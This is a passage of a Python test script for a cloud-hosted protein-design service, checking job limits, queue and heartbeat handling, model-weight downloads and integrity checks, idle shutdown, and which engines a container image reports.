    check("a structure that is not one is refused",
          world.call("POST", "/placer", {"pdb": "not a pdb"},
                     function="submit")["statusCode"] == 400)
    check("and so is a site PLACER cannot read",
          world.call("POST", "/placer",
                     {"pdb": scored, "site": {"targetRes": "A45"}},
                     function="submit")["statusCode"] == 400)

    # The sample count is the work out here, so it has a cap of its own:
    # MAX_DESIGNS caps the *results*, which for this stage is `keep`, and that
    # says nothing about how long the GPU runs.
    #
    # Two different limits, and the difference is deliberate. A number PLACER
    # itself would not accept is refused with that reason, here and on a
    # laptop alike; a number this *deployment* will not spend is lowered the
    # way MAX_DESIGNS is. Refusing the second would make the hosted API
    # answer differently from the local one for a request that is perfectly
    # legal, and lowering the first would accept nonsense.
    check("a sample count PLACER would not take is refused, not lowered",
          world.call("POST", "/placer", {
              "pdb": scored, "site": {"targetRes": "A-45"},
              "settings": {"samples": 5000},
          }, function="submit")["statusCode"] == 400)

    capped = world.call("POST", "/placer", {
        "pdb": scored, "site": {"targetRes": "A-45"},
        "settings": {"samples": 350, "keep": 99},
    }, function="submit")
    check("but one this deployment will not spend is lowered to its cap",
          capped["statusCode"] == 200 and capped["json"]["samples"] == 200,
          str(capped["json"].get("samples")))
    # Lowering one without the other leaves a progress bar that never fills:
    # `keep` is what `numDesigns` counts, and it cannot exceed the samples.
    held = world.call("GET", f"/jobs/{capped['json']['id']}", function="api")["json"]
    check("and `keep` is squared up with it, so the total is reachable",
          held["total"] <= 200, str(held.get("total")))


section("scoring a site while the sequence is designed, hosted")
with World() as world:
    scored = Path("tools/fixtures/1ubq.pdb").read_text()

    both = world.call("POST", "/fold", {
        "pdb": scored, "name": "design.pdb", "chains": ["A"],
        "settings": {"numDesigns": 4, "scoreSite": True, "siteResidue": "A-45"},
    }, function="submit")
    check("one job can do stage two and stage three",
          both["statusCode"] == 200, str(both["json"])[:120])
    check("and says what it will score, since it may have been inferred",
          both["json"]["scoring"]["site"] == {"targetRes": "A-45"},
          str(both["json"].get("scoring")))
    check("which is still there when the job is read back",
          world.call("GET", f"/jobs/{both['json']['id']}",
                     function="api")["json"]["scoring"]["mode"] == "pocket")

    # The samples are per design here, so the work is the product. Bounded by
    # the same total one standalone score may spend, which means asking for
    # more designs buys each of them fewer models rather than multiplying the
    # bill.
    wide = world.call("POST", "/fold", {
        "pdb": scored, "name": "design.pdb", "chains": ["A"],
        "settings": {"numDesigns": 8, "scoreSite": True, "siteResidue": "A-45",
                     "siteSamples": 400},
    }, function="submit")
    check("the sample count is divided by the designs rather than multiplied by them",
          wide["json"]["scoring"]["samples"] * wide["json"]["total"] <= 200,
          f"{wide['json']['scoring']['samples']} x {wide['json']['total']}")
    check("a site PLACER cannot read is refused before anything is queued",
          world.call("POST", "/fold", {
              "pdb": scored, "name": "design.pdb", "chains": ["A"],
              "settings": {"scoreSite": True, "siteResidue": "A45"},
          }, function="submit")["statusCode"] == 400)
    check("and so is a job with nowhere to look and nothing picked",
          world.call("POST", "/fold", {
              "pdb": scored, "name": "design.pdb", "chains": ["A"],
              "settings": {"scoreSite": True},
          }, function="submit")["statusCode"] == 400)
    check("an ordinary fold job carries no scoring field at all",
          "scoring" not in world.call("POST", "/fold", {
              "pdb": scored, "name": "design.pdb", "chains": ["A"],
              "settings": {"numDesigns": 2},
          }, function="submit")["json"])


section("a job from end to end")
with Box() as box:
    job_id = box.enqueue()
    box.worker.run(rounds=1)

    job = box.job(job_id)
    check("the job is done", job["status"] == "done", job.get("error", ""))
    check("both designs were kept", len(job["designs"]) == 2)
    check("the coordinates went to the bucket",
          ("proteincad-data", f"results/{job_id}/design_000.pdb") in box.s3.objects)
    check("the record points at them, and counts the atoms",
          job["designs"][0]["key"] == f"results/{job_id}/design_000.pdb"
          and job["designs"][0]["atoms"] == 30)
    check("the command that ran is kept, so a dropped setting is visible",
          "run_inference" in job["command"])
    check("the message was deleted", len(box.sqs.deleted) == 1)
    check("the scratch directory was cleaned up",
          not (Path(box.temp) / job_id).exists())
    check("the browser sees it finished",
          box.call("GET", f"/jobs/{job_id}", function="api")["json"]["status"] == "done")

section("a job that fails is failed, not retried")
with Box(container=None) as box:
    box.worker._run_container = box.crashed
    job_id = box.enqueue()
    box.worker.run(rounds=1)
    job = box.job(job_id)
    check("a container that exits non-zero fails the job", job["status"] == "failed")
    check("and the message is deleted rather than redelivered",
          box.sqs.deleted == ["r0"], str(box.sqs.deleted))
    check("the reason names the exit status and what it said",
          "137" in job["error"] and "CUDA" in job["error"], job["error"][:90])

with Box() as box:
    box.worker._run_container = box.timed_out
    job_id = box.enqueue()
    box.worker.run(rounds=1)
    job = box.job(job_id)
    check("a job that hits the time limit fails", job["status"] == "failed")
    check("the message is deleted", len(box.sqs.deleted) == 1)
    check("the message names the limit in minutes",
          "60 minute" in job["error"], job["error"][:80])

with Box() as box:
    box.worker._run_container = box.silent
    job_id = box.enqueue()
    box.worker.run(rounds=1)
    check("a container that left no result file fails the job",
          box.job(job_id)["status"] == "failed")
    check("and says so plainly", "no result file" in box.job(job_id)["error"])

with Box() as box:
    box.worker._run_container = box.empty_designs
    job_id = box.enqueue()
    box.worker.run(rounds=1)
    job = box.job(job_id)
    check("a design with no atoms is not stored as one", job["designs"] == [])
    check("and the job is failed rather than quietly done", job["status"] == "failed")
    check("nothing was uploaded",
          not any(key.startswith("results/") for _, key in box.s3.objects))

section("a worker that dies is the only retry")
with Box() as box:
    def explodes(command, job_id, timeout):
        raise Boom("the box lost its disk")

    box.worker._run_container = explodes
    job_id = box.enqueue()
    crashed = False
    try:
        box.worker.run(rounds=1)
    except Boom:
        crashed = True
    check("an error in the worker itself is not swallowed", crashed)
    check("the message is left on the queue for SQS to hand back",
          box.sqs.deleted == [], str(box.sqs.deleted))
    check("the job is still marked running, for the next worker to claim",
          box.job(job_id)["status"] == "running")

section("claiming")
with Box() as box:
    job_id = box.enqueue()
    box.call("POST", f"/jobs/{job_id}/cancel", function="api")
    box.worker.run(rounds=1)
    check("a job cancelled while queued is never run", box.container_calls == [])
    check("and its message is dropped", len(box.sqs.deleted) == 1)
    check("it stays cancelled", box.job(job_id)["status"] == "cancelled")

with Box() as box:
    job_id = box.enqueue()
    box.dynamo.update_item(TableName="proteincad-jobs", Key=cloud_api.job_key(job_id),
                           **cloud_api.set_fields(status="running", heartbeat=box.clock - 10))
    check("a job whose worker is still beating cannot be taken",
          box.worker.claim(job_id) is None)

    box.dynamo.update_item(TableName="proteincad-jobs", Key=cloud_api.job_key(job_id),
                           **cloud_api.set_fields(heartbeat=box.clock - 600))
    check("a job whose worker went quiet can be taken back",
          (box.worker.claim(job_id) or {}).get("status") == "running")

section("the heartbeat")
with Box() as box:
    job_id = box.enqueue()
    box.worker.claim(job_id)
    work = Path(box.temp) / job_id
    work.mkdir(parents=True, exist_ok=True)
    (work / "progress.json").write_text(json.dumps(
        {"stage": "diffusing step 30 of 50", "progress": 1, "command": "run_inference.py"}))

    beat = box.worker.heartbeat(job_id, work, {"ReceiptHandle": "r0"})
    beat.beat()
    job = box.job(job_id)
    check("what the model is doing reaches the record",
          job["stage"] == "diffusing step 30 of 50")
    check("and so does how far it has got", job["progress"] == 1)
    check("the message is kept out of anybody else's hands",
          box.sqs.extended == [("r0", 900)], str(box.sqs.extended))
    check("the beat itself is recorded, which is what a takeover looks at",
          job["heartbeat"] == box.clock)

    box.call("POST", f"/jobs/{job_id}/cancel", function="api")
    beat.beat()
    check("a cancel is noticed", beat.cancelled is True)
    check("and the container is stopped", box.stopped_containers == [job_id])

with Box() as box:
    job_id = box.enqueue()

    class Cancelling:
        cancelled = True

        def start(self):
            pass

        def stop(self):
            pass

    box.worker.heartbeat = lambda *a: Cancelling()
    box.worker.run(rounds=1)
    check("a job cancelled mid-run is recorded as cancelled, not failed",
          box.job(job_id)["status"] == "cancelled")

section("a machine in the middle of a job is still there")
# The machine record used to be written by the main loop and by nothing else, and
# the main loop is inside handle() for as long as a job takes. So every job longer
# than MACHINE_STALE made a working machine read `gone`, took every downloaded
# model with it, and -- because submitting trusts the same answer -- was one more
# job away from starting a second card beside the first. Seen on 2026-11-29.


def wait_for_beat(box, seconds=5.0):
    """Until the machine's record has caught up with the clock, or not."""
    until = time.time() + seconds
    while time.time() < until:
        if float(box.machine_record().get("heartbeat") or 0) >= box.clock:
            return True
        time.sleep(0.01)
    return False


class Fast:
    """The real threads, beating every hundredth of a second, on one clock."""

    def __init__(self, box):
        self.box = box

    def __enter__(self):
        self.was = sqs_worker.HEARTBEAT, cloud_api.now
        self.box.clock = time.time()
        sqs_worker.HEARTBEAT = 0.01
        cloud_api.now = lambda: self.box.clock

    def __exit__(self, *_):
        sqs_worker.HEARTBEAT, cloud_api.now = self.was


with Box() as box:
    seen = {}

    def long_job(command, job_id, timeout):
        box.clock += 600
        seen["beat"] = wait_for_beat(box)
        seen["view"] = box.call("GET", "/machine", function="api")["json"]
        launched = len(box.ec2.launched)
        seen["second"] = box.enqueue()
        seen["waker"] = cloud_api.waker({})
        seen["started"] = len(box.ec2.launched) - launched
        return box.plain_success(command, job_id, timeout)

    box.worker._run_container = long_job
    with Fast(box):
        job_id = box.enqueue()
        box.worker.run(rounds=1)
        left = [t for t in threading.enumerate() if t.name == "proteincad-machine"]
    check("ten minutes into a job the machine's record is still being beaten",
          seen["beat"] is True)
    check("so the panel says ready, not gone", seen["view"]["state"] == "ready",
          seen["view"]["state"])
    check("and the weights on its disk are still reported there",
          {m["id"]: m["state"] for m in seen["view"]["models"]}["rfdiffusion"] == "ready")
    check("and another job neither starts a second card, nor does the five-minute rule",
          seen["started"] == 0, str(seen["waker"]))
    check("the job it was in the middle of is unaffected",
          box.job(job_id)["status"] == "done", box.job(job_id).get("error", ""))
    check("and the beating stops with the job", left == [], str(left))

with Box() as box:
    seen = {}
    arrive = box.worker._download

    def slow(key, path, progress):
        if "beat" not in seen:
            box.clock += 600
            seen["beat"] = wait_for_beat(box)
            seen["view"] = box.call("GET", "/machine", function="api")["json"]
        return arrive(key, path, progress)

    box.worker._download = slow
    with Fast(box):
        box.worker.announce("ready")
        box.model_is("esmfold", "wanted")
        box.worker.serve_downloads()
    check("nor does a long download make the machine disappear",
          seen.get("beat") is True and seen["view"]["state"] == "ready", str(seen.get("beat")))

for what, state, instance in (("a replacement being launched", "launching", ""),
                              ("another machine's record", "ready", "i-000000000002"),
                              ("a goodbye already said", "gone", "i-000000000001")):
    with Box() as box:
        box.machine_is(state, instance_id=instance, heartbeat=5.0)
        box.worker.touch()
        record = box.machine_record()
        check(f"a beat never writes over {what}",
              (record["state"], record["instance_id"], record["heartbeat"])
              == (state, instance, 5.0), str(record))

section("weights arrive when they are wanted")
with Box() as box:
    check("a fresh machine has no weights at all",
          not box.worker.have_model("rfdiffusion"))

    ok = box.worker.download_model("rfdiffusion")
    check("downloading one works", ok is True)
    check("every file came from the bucket",
          sorted(box.downloads) == ["weights/rfdiffusion/Base_ckpt.pt",
                                    "weights/rfdiffusion/Complex_base_ckpt.pt"])
    check("and it is marked ready afterwards", box.worker.have_model("rfdiffusion"))
    check("the record says so, for the panel",
          box.model_record("rfdiffusion")["state"] == "ready")
    check("with the size it reported while downloading",
          box.model_record("rfdiffusion")["total"] > 0)
    check("nothing is left half-written",
          not list(Path(box.temp, "weights", "rfdiffusion").glob("*.part")))

    box.downloads.clear()
    box.worker.download_model("rfdiffusion")
    check("asking again does not fetch it twice", box.downloads == [])

# The bug that made a correct 5.5 GB publish unusable: both halves of the
# pipeline keyed by basename, so the hub cache tree ESM3's collector builds
# was flattened on the way up and again on the way down. The loader then
# resolved by repo id, found no snapshot directory, and failed offline with
# LocalEntryNotFoundError on a mount that was completely full.
with Box() as box:
    check("a nested cache is fetched", box.worker.download_model("esm3") is True)
    _esm3_dir = Path(box.temp, "weights", "esm3")
    _landed = sorted(p.relative_to(_esm3_dir).as_posix()
                     for p in _esm3_dir.rglob("*") if p.is_file()
                     and not p.name.startswith("."))
    check("and laid down under the path it was published at, not by basename",
          "hub/models--biohub--esm3-sm-open-v1/snapshots/a1b2c3/data/weights/"
          "esm3_sm_open_v1.pth" in _landed, "; ".join(_landed)[:120])
    check("so the snapshot directory the loader opens actually exists",
          any(_esm3_dir.glob("hub/models--*/snapshots/*/*")),
          "this glob is exactly what the worker's pre-flight check runs")
    check("every file arrived, none collapsed onto another's name",
          len(_landed) == 3, f"{len(_landed)} of 3")
    check("nothing is left half-written in a subdirectory",
          not list(_esm3_dir.rglob("*.part")))
    check("and the flat collections are unchanged by any of this",
          box.worker.download_model("proteinmpnn") is True
          and (Path(box.temp, "weights", "proteinmpnn", "v_48_020.pt")).is_file(),
          "relative_to on a flat tree is the basename it always was")

    # The rename, from the other side. The weights are published under
    # whichever id the hub calls current; the GPU image pins no `esm` version,
    # so one built before the rename asks for the old id and one built after
    # asks for the new. The cache is made to answer to both rather than
    # betting on which image is out there.
    _hub = _esm3_dir / "hub"
    _aliases = cw.esm3_cache_aliases()
    check("both names for the repo are known", len(_aliases) == 2, ", ".join(_aliases))
    check("and the cache answers to each of them",
          all((_hub / alias).is_dir() for alias in _aliases),
          ", ".join(f"{a}={'yes' if (_hub/a).is_dir() else 'NO'}" for a in _aliases))
    _legacy = _hub / "models--EvolutionaryScale--esm3-sm-open-v1"
    check("the old name reaches the same snapshot the new one does",
          (_legacy / "snapshots" / "a1b2c3" / "config.json").is_file(),
          "this is the exact path an image built before the rename opens")
    check("the alias is a link rather than a second 5.5 GB copy",
          _legacy.is_symlink(), "storage and boot time both stay the same")
    check("and it is relative, because the directory is bind-mounted elsewhere",
          not os.path.isabs(os.readlink(_legacy)), os.readlink(_legacy))
    check("downloading again over an existing alias does not fail",
          box.worker.download_model("esm3") is True)

# The other half of the same fix, in the publisher.
_publisher = (ROOT / "deploy" / "aws" / "worker" / "publish-weights.py").read_text()
check("the publisher keys by the path under the model, not the bare filename",
      "path.relative_to(local).as_posix()" in _publisher,
      "a basename key flattens whatever the collector built")
check("and it is not still using the basename for the key",
      'key = f"{PREFIX}{name}/{path.name}"' not in _publisher)

with Box() as box:
    box.dynamo.update_item(TableName="proteincad-jobs",
                           Key=cloud_api.model_key("esmfold"),
                           **cloud_api.set_fields(state="wanted", bytes=0, total=1))
    box.worker.serve_downloads()
    check("a model somebody pressed the button for is fetched",
          box.worker.have_model("esmfold"))
    check("and the machine says it is ready while it does it",
          box.machine_record()["state"] == "ready")
    check("models nobody asked for are left alone",
          not box.worker.have_model("rfdiffusion"))

with Box() as box:
    # Two buttons pressed together. The small one should not sit behind the
    # big one for as long as the big one takes.
    for name in ("proteinmpnn", "esmfold"):
        box.dynamo.update_item(TableName="proteincad-jobs",
                               Key=cloud_api.model_key(name),
                               **cloud_api.set_fields(state="wanted", bytes=0, total=1))
    box.worker.serve_downloads()
    check("two models asked for at once both arrive",
          box.worker.have_model("proteinmpnn") and box.worker.have_model("esmfold"))
    check("and both are marked ready",
          box.model_record("proteinmpnn")["state"] == "ready"
          and box.model_record("esmfold")["state"] == "ready")

section("a weight that arrives damaged")
with Box(corrupt={("rfdiffusion", "Complex_base_ckpt.pt")}) as box:
    ok = box.worker.download_model("rfdiffusion")
    check("a file that does not match the manifest fails the model", ok is False)
    check("the model is not marked ready", not box.worker.have_model("rfdiffusion"))
    record = box.model_record("rfdiffusion")
    check("the record says failed", record["state"] == "failed")
    check("and names both hashes, so it is diagnosable",
          "expected" in record["error"] and "got" in record["error"],
          record["error"][:80].replace("\n", " "))
    check("the damaged file is deleted rather than left to be loaded",
          not list(Path(box.temp, "weights", "rfdiffusion").glob("*.part")))
    check("the good file that came first is not passed off as a complete model",
          not (Path(box.temp, "weights", "rfdiffusion", ".complete")).exists())

    job_id = box.enqueue()
    box.worker.run(rounds=1)
    check("a job needing it fails rather than running without weights",
          box.job(job_id)["status"] == "failed")
    check("and says which model it could not get",
          "rfdiffusion" in box.job(job_id)["error"], box.job(job_id)["error"][:70])
    check("the container was never started", box.container_calls == [])

section("a job fetches what it needs without being asked")
with Box() as box:
    job_id = box.enqueue()
    box.worker.run(rounds=1)
    check("the job ran", box.job(job_id)["status"] == "done", box.job(job_id).get("error", ""))
    check("having fetched RFdiffusion on the way",
          box.worker.have_model("rfdiffusion"))
    check("and only what it needed", not box.worker.have_model("esmfold"))

section("shutting down, which destroys the machine")
with Box() as box:
    # Tested at the boundary rather than from a number comfortably past it.
    # This window is what the machine costs when nobody is using it, so that it
    # is the *configured* window is the point, not a detail.
    window = box.worker.idle_seconds
    check("the worker takes its window from the configuration",
          window == int(WORKER_ENV["PROTEINCAD_IDLE_MINUTES"]) * 60, f"{window}s")

    box.worker.last_worked = box.clock - (window - 60)
    box.worker.run(rounds=1)
    check("a minute inside the window it stays up", box.powered_off == [],
          str(box.powered_off))

    box.worker.last_worked = box.clock - (window + 60)
    box.worker.run(rounds=1)
    check("an idle worker with an empty queue shuts itself down",
          box.powered_off == [True])
    check("the record says the machine has gone, before it goes",
          box.machine_record()["state"] == "gone")
    check("no StopInstances call was made", 
          not any(c[0] == "stop" for c in box.ec2.calls), str(box.ec2.calls))
    check("no TerminateInstances call either",
          not any(c[0] == "terminate" for c in box.ec2.calls))
    check("in fact nothing was said to EC2 at all", box.ec2.calls == [])

with Box() as box:
    box.worker.last_worked = box.clock - 40 * 60
    box.sqs.visible = 2
    box.worker.run(rounds=1)
    check("a queue with work in it keeps the machine up", box.powered_off == [])
    check("and the record still says ready", box.machine_record()["state"] == "ready")

with Box(PROTEINCAD_IDLE_MINUTES="0") as box:
    box.worker.last_worked = box.clock - 24 * 3600
    box.worker.run(rounds=1)
    check("zero minutes means never shut down", box.powered_off == [])

with Box() as box:
    class Blind:
        def receive_message(self, **_):
            return {}

        def get_queue_attributes(self, **_):
            raise Boom("throttled")

    cloud_api.set_client("sqs", Blind())
    box.worker.last_worked = box.clock - 40 * 60
    box.worker.run(rounds=1)
    check("a queue it cannot read keeps the machine up rather than risking a job",
          box.powered_off == [])

with Box() as box:
    # The race the five-minute rule exists for: a message lands between the
    # check that decided to stop and the shutdown itself.
    box.worker.last_worked = box.clock - 40 * 60
    depths = [0, 3]
    box.worker.queue_depth = lambda: depths.pop(0) if depths else 0
    box.worker.run(rounds=1)
    check("a message arriving mid-shutdown cancels it", box.powered_off == [])
    check("and the machine says it is ready again",
          box.machine_record()["state"] == "ready")

section("the container's hand-rolled arguments, against what reads them")
# The image does not run argparse. model_runner.py builds an Arguments object by
# hand, so every attribute build_generator reads has to be declared there -- and
# an attribute that is merely absent does not fail, it silently takes the
# fallback. That is how ESM3 came to be looked for in the container's main
# interpreter instead of its own virtualenv, and the symptom was
# "No module named 'esm'" on a machine where esm was installed.
#
# Checked by building the real generator from the real shim, because the bug is
# the gap between two files and nothing inside either one is wrong.
_worker_dir = ROOT / "deploy" / "aws" / "worker"
sys.path.insert(0, str(_worker_dir))
sys.path.insert(0, str(ROOT / "proteincad"))      # `import colab_worker`, as /app does
_saved_env = dict(os.environ)
os.environ["PROTEINCAD_ESM3_PYTHON"] = "/opt/esm3/bin/python"
os.environ["PROTEINCAD_ESM3_HOME"] = "/models/esm3"
try:
    import model_runner  # noqa: E402

    shim = model_runner.Arguments()
    built = cw.build_generator(shim)
    check("the image serves every backbone engine and stages two and three",
          sorted(built.stages) == ["binder", "dock", "ensemble", "esm3", "fold", "placer",
                                   "predict", "prodit", "proteina", "rfdiffusion3",
                                   "rfdiffusion_aa"],
          str(sorted(built.stages)))
    check("and ESM3 is run with its own interpreter, not the container's",
          built.stages["esm3"].python == "/opt/esm3/bin/python",
          built.stages["esm3"].python)
    check("which is where the image actually installed it",
          "/opt/esm3" in built.stages["esm3"].python)
    check("and Proteina with its own, which is never the container's",
          built.stages["proteina"].python != shim.python,
          built.stages["proteina"].python)
    check("the one the image builds with uv",
          built.stages["proteina"].python == "/opt/proteina/.venv/bin/python",
          built.stages["proteina"].python)

    # The general form: whatever build_generator reaches for on the arguments
    # object, the shim has to carry. Derived from the source so a new setting
    # added to one file and not the other shows up here.
    import inspect
    import re
    reads = set(re.findall(r'getattr\(args, "(\w+)"', inspect.getsource(cw.build_generator)))
    reads |= set(re.findall(r'args\.(\w+)', inspect.getsource(cw.build_generator)))
    missing = sorted(r for r in reads if not hasattr(shim, r))
    check("the shim declares every argument build_generator reads",
          not missing, ", ".join(missing) or f"{len(reads)} read, all present")

    # And the weights check in the same file has to agree about the engine.
    check("an ESM3 job with no weights mounted is refused by name",
          "ESM3" in model_runner.check_weights(
              {"kind": "binder", "engine": "esm3", "run": {}}),
          model_runner.check_weights({"kind": "binder", "engine": "esm3", "run": {}})[:70])
    check("and a stage-two job is not asked about backbone weights at all",
          model_runner.check_weights({"kind": "fold"}) == "")
    check("the refusal offers the alternative to publishing 5.5 GB",
          "PROTEINCAD_ESM3_TOKEN" in model_runner.check_weights(
              {"kind": "binder", "engine": "esm3", "run": {}}))

    # A token turns the same job into one that needs no weights at all: the
    # engine calls the hosted model, so there is nothing on the mount to check
    # for. This is the whole point of configuring one on a GPU box.
    os.environ["PROTEINCAD_ESM3_TOKEN"] = "tok-not-real"
    try:
        check("with a token there are no weights to be missing",
              model_runner.check_weights(
                  {"kind": "binder", "engine": "esm3", "run": {}}) == "",
              "the model is reached over HTTP")
        _hosted = cw.build_generator(model_runner.Arguments())
        check("and the engine is built to call the API rather than load them",
              _hosted.stages["esm3"].api_url == cw.ESM3_API_URL,
              _hosted.stages["esm3"].api_url)
        check("with the token carried to it, not left in the request file",
              _hosted.stages["esm3"].token == "tok-not-real")
    finally:
        os.environ.pop("PROTEINCAD_ESM3_TOKEN", None)
    check("and without one it still expects the local cache, as an offline image must",
          cw.build_generator(model_runner.Arguments()).stages["esm3"].api_url == "")
    check("an RFdiffusion job is unaffected by any of this",
          "ESM3" not in model_runner.check_weights(
              {"kind": "binder", "engine": "rfdiffusion", "run": {}}))

    # The same gap again, one engine along. check_weights answers RFdiffusion in
    # its fall-through, so an engine added to the catalogue without a branch
    # here does not fail -- it reports the wrong missing file. A Proteina job
    # was told it needed Complex_base_ckpt.pt, which its engine cannot load and
    # which publishing would not help.
    _pj = {"kind": "binder", "engine": "proteina", "mode": "binder", "run": {}}
    check("a Proteina job is not told it needs an RFdiffusion checkpoint",
          "ckpt.pt" not in model_runner.check_weights(_pj),
          model_runner.check_weights(_pj)[:90])
    check("it is told which of its own checkpoints is missing",
          "complexa.ckpt" in model_runner.check_weights(_pj),
          model_runner.check_weights(_pj)[:90])
    check("and how to publish them",
          "build.sh weights proteina" in model_runner.check_weights(_pj),
          model_runner.check_weights(_pj)[-60:])
    # Each protocol loads a different pair, so the refusal has to name the
    # right one. Reporting the protein checkpoint for a ligand job would send
    # somebody to publish 7 GB they already have.
    _lj = dict(_pj, mode="ligand")
    check("a ligand job names the ligand pair, not the protein one",
          "complexa_ligand.ckpt" in model_runner.check_weights(_lj)
          and "weights proteina_ligand" in model_runner.check_weights(_lj),
          model_runner.check_weights(_lj)[:110])
    check("and looks for it on its own mount",
          "/models/proteina_ligand" in model_runner.check_weights(_lj),
          model_runner.check_weights(_lj)[:110])

    # The all-atom engine's one checkpoint. Checked before the job runs for the
    # reason the whole function exists -- with no network the download it would
    # attempt fails inside a loader, naming a URL -- and checked by SIZE as
    # well as presence, because a short torch pickle fails at load with an
    # EOFError that names nothing.
    _aj = {"kind": "binder", "engine": "rfdiffusion_aa", "mode": "ligand"}
    _said = model_runner.check_weights(_aj)
    check("an all-atom job is told which checkpoint is missing, and how to get it",
          cw.RFAA_WEIGHTS_FILE in _said
          and "weights rfdiffusion_aa" in _said, _said[:110])
    check("and it is never told to look for an RFdiffusion checkpoint instead",
          "Complex_base_ckpt" not in _said and "Base_ckpt" not in _said, _said[:110])

    _tj = {"kind": "binder", "engine": "rfdiffusion3", "mode": "rotor"}
    _said = model_runner.check_weights(_tj)
    check("an RFdiffusion3 job is told which checkpoint is missing, and how to get it",
          cw.RFD3_WEIGHTS_FILE in _said and "weights rfdiffusion3" in _said, _said[:110])
    _short = Path(tempfile.mkdtemp())
    (_short / cw.RFD3_WEIGHTS_FILE).write_text("x")
    model_runner.Arguments.rfd3_weights = str(_short)
    check("and one that did not finish downloading is refused by its size",
          "should be" in model_runner.check_weights(_tj), model_runner.check_weights(_tj)[:100])
    model_runner.Arguments.rfd3_weights = ""

    # The same failure from the other side: not an engine this build has whose
    # weights are missing, but an engine this build has never heard of.
    #
    # `engine_of` answers an unrecognised name with the default engine, which
    # is right for an ABSENT key -- every spec written before there was a
    # second engine is an RFdiffusion job -- and wrong for a name that arrived
    # after this image was built. The job is then checked, run and billed as
    # RFdiffusion. That is what happened to the first real RFdiffusionAA job:
    # the host fetched the 1.3 GB checkpoint the spec asked for, mounted it,
    # and the container refused the job for the absence of `Base_ckpt.pt` --
    # which belongs to the engine it had quietly been demoted to. The weights
    # it needed were on the mount the whole time.
    #
    # Only an image older than the spec it is handed can reach this:
    # `validate_spec` refuses an unknown engine on the way in. Which is the
    # point -- that is exactly when nothing else will say so.
    _future = model_runner.check_weights(
        {"kind": "binder", "engine": "a-model-from-next-year", "run": {}})
    check("an engine this image has never heard of is refused by name",
          "a-model-from-next-year" in _future, _future[:90])
    check("and not quietly run as RFdiffusion instead",
          "Base_ckpt" not in _future and "Present:" not in _future, _future[:120])
    check("saying which engines it does have, so the gap is readable",
          all(name in _future for name in cw.ENGINES_BY_ID), _future[:140])
    check("and which build this is, which is the fact that explains it",
          cw.code_version() in _future, _future[-150:])
    check("and the one command that replaces an image",
          "build.sh image" in _future, _future[-90:])
    check("an absent engine is still RFdiffusion, because every old spec is one",
          "Base_ckpt" in model_runner.check_weights({"kind": "binder", "run": {}}),
          model_runner.check_weights({"kind": "binder", "run": {}})[:70])

    # What that fall-through says when it is right. It told people for a year
    # to "run fetch-weights on the box", which is not a command in this
    # repository, on the machine, or anywhere else -- the one piece of advice
    # in the message, and it named nothing that exists.
    _plain_rf = model_runner.check_weights({"kind": "binder", "run": {}})
    check("a real missing-checkpoint message names a command that exists",
          "fetch-weights" not in _plain_rf, _plain_rf[-110:])
    check("and it is the one that publishes them",
          "build.sh weights" in _plain_rf, _plain_rf[-110:])

    # Asked what it is, without running a job. The pre-flight half of `worker`:
    # that field is only knowable after paying for a run, and this is the same
    # fact before anybody submits anything.
    _report = model_runner.report()
    check("the image can say which model code it holds, without running a job",
          _report["worker"] == cw.code_version(), str(_report["worker"]))
    check("and which engines it actually has an environment for",
          set(_report["engines"]) <= set(cw.ENGINES_BY_ID), str(_report["engines"]))
    check("which is not simply the engine table, because WITH_RFAA=0 is a build",
          "engines" in _report and isinstance(_report["engines"], list),
          "an image that lists a model it cannot run is a button that does nothing")
    _buffer = io.StringIO()
    with contextlib.redirect_stdout(_buffer):
        _code = model_runner.main(["--report"])
    check("the flag prints it as one line of JSON and runs nothing",
          _code == 0 and json.loads(_buffer.getvalue())["worker"] == cw.code_version(),
          _buffer.getvalue()[:80])

    # The WITHOUT= path, which is the reason `engines` is a probe and not a
    # list: `WITHOUT=rfaa deploy/aws/worker/build.sh image` ships an image
    # whose engine table still names RFdiffusionAA and whose /opt/rfaa is not
    # there. Claiming that engine would be a menu entry that takes a job and
    # fails at the first import.
    _real = Path(tempfile.mkdtemp()) / "python"
    _real.write_text("#!/bin/sh\n")
    os.environ["PROTEINCAD_RFAA_PYTHON"] = str(_real)
    importlib.reload(model_runner)
    check("an engine whose interpreter is in the image is reported",
          "rfdiffusion_aa" in model_runner.report()["engines"],
          str(model_runner.report()["engines"]))
    os.environ["PROTEINCAD_RFAA_PYTHON"] = str(_real) + "-not-here"
    importlib.reload(model_runner)
    check("and one left out by the build is not claimed",
          "rfdiffusion_aa" not in model_runner.report()["engines"],
          str(model_runner.report()["engines"]))
    os.environ["PROTEINCAD_RFAA_PYTHON"] = "/opt/rfaa/bin/python"
    os.environ["PROTEINCAD_RFD3_PYTHON"] = str(_real)
    importlib.reload(model_runner)
    check("RFdiffusion3 is reported by the same rule",
          "rfdiffusion3" in model_runner.report()["engines"],
          str(model_runner.report()["engines"]))
    os.environ["PROTEINCAD_RFD3_PYTHON"] = "/opt/rfd3/bin/python"
    importlib.reload(model_runner)
    check("and an image built without it does not claim it",
          "rfdiffusion3" not in model_runner.report()["engines"])

    # LigandMPNN has no interpreter of its own: it is RFdiffusion3's. So the
    # image has it exactly when that environment is there, and a build that
    # leaves RFdiffusion3 out leaves it out -- which the report has to say, or
    # the API would offer a sequence designer to a machine that cannot run one.
    check("an image without RFdiffusion3 does not claim LigandMPNN either",
          "ligandmpnn" not in model_runner.report()["tools"],
          str(model_runner.report()["tools"]))
    os.environ["PROTEINCAD_RFD3_PYTHON"] = str(_real)
    importlib.reload(model_runner)
    check("one that has it reports LigandMPNN among its tools",
          "ligandmpnn" in model_runner.report()["tools"], str(model_runner.report()["tools"]))
    check("beside the ones it always reported",
          {"placer", "boltz1", "rpxdock"} >= set(model_runner.report()["tools"]) - {"ligandmpnn"})
    os.environ["PROTEINCAD_RFD3_PYTHON"] = "/opt/rfd3/bin/python"
    os.environ["PROTEINCAD_LIGANDMPNN_PYTHON"] = str(_real)
    importlib.reload(model_runner)
    check("an interpreter named for it is believed on its own",
          "ligandmpnn" in model_runner.report()["tools"])
    check("and the build's own arguments carry both of its settings",
          model_runner.Arguments.ligandmpnn_python == str(_real)
          and hasattr(model_runner.Arguments, "ligandmpnn_weights"))
    check("and the generator it builds from them uses them",
          cw.build_generator(model_runner.Arguments()).stages["fold"].ligandmpnn.python
          == str(_real))
    _mount = Path(tempfile.mkdtemp(prefix="ligandmpnn-"))
    for _name in ("ligandmpnn_v_32_010_25.pt", "ligandmpnn_v_32_020_25.pt"):
        with open(_mount / _name, "wb") as _handle:
            _handle.truncate(cw.LIGANDMPNN_WEIGHTS[_name]["bytes"])
